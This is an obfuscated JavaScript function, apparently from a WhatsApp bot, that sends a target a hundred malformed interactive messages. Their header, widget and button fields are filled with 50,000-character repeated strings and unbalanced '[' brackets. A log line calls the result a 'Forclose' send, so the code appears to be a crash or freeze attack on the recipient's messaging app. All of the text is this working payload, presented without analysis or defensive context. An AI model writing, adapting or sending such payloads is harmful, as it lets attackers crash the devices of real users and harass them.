    async function _0x59d058(_0x206ac3, _0x3d330d) {
      const _0x1e0219 = {};
      let _0x478390 = 0;
      for (let _0x2d707e = 0; _0x2d707e < 100; _0x2d707e++) {
        try {
          const _0x5c7d59 = {
            interactiveMessage: {
              header: {
                title: "".repeat(50000),
                subtitle: "".repeat(50000),
                bloksWidget: {
                  uuid: "".repeat(50000),
                  data: "[".repeat(50001),
                  type: "".repeat(50000),
                  fallback: "".repeat(50000)
                }
              },
              body: {
                text: ""
              },
              nativeFlowMessage: {
                buttons: "[".repeat(50000)
              }
            }
          };
          await _0x12c34f.relayMessage(_0x3d330d, _0x5c7d59, _0x1e0219, {
            noSelfSync: true
          });
          _0x478390++;
          console.log("Successed Send Bvgs Forclose New (" + _0x478390 + ")");
        } catch (_0x597a3c) {
          console.log("err: " + _0x597a3c.message);
        }
      }
    }
